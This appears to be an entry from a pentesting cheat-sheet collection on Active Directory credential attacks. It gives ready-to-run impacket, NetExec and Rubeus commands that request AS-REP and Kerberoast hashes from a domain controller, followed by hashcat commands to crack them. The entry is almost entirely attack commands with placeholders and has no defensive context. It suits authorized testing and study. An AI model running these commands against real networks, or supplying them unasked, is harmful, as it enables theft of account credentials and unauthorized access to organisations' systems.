---
title: AS-REP roasting and Kerberoasting
description: Request and crack AS-REP hashes for accounts without Kerberos pre-authentication, and service tickets for accounts with SPNs.
status: unverified
origin: privilege-escalation/active-directory-privesc.md §3–4
related:
  - active-directory/acl-abuse
  - post-exploitation/credential-looting
sources:
  - impacket
---

## AS-REP Roasting (users with "do not require preauth")

```bash
# Find + roast in one shot
impacket-GetNPUsers DOMAIN/ -usersfile users.txt -no-pass -dc-ip DC_IP
impacket-GetNPUsers DOMAIN/USER:PASS -request -dc-ip DC_IP -format hashcat
nxc ldap DC_IP -u USER -p PASS --asreproast asrep.txt
# Crack
hashcat -m 18200 asrep.txt rockyou.txt
```

## Kerberoasting (service accounts with SPNs)

```bash
impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip DC_IP -request -outputfile kerb.txt
nxc ldap DC_IP -u USER -p PASS --kerberoasting kerb.txt
# Windows / Rubeus
PS> .\Rubeus.exe kerberoast /outfile:kerb.txt /nowrap
# Crack
hashcat -m 13100 kerb.txt rockyou.txt
# Targeted Kerberoast (if you have GenericWrite over a user → set a fake SPN)
```
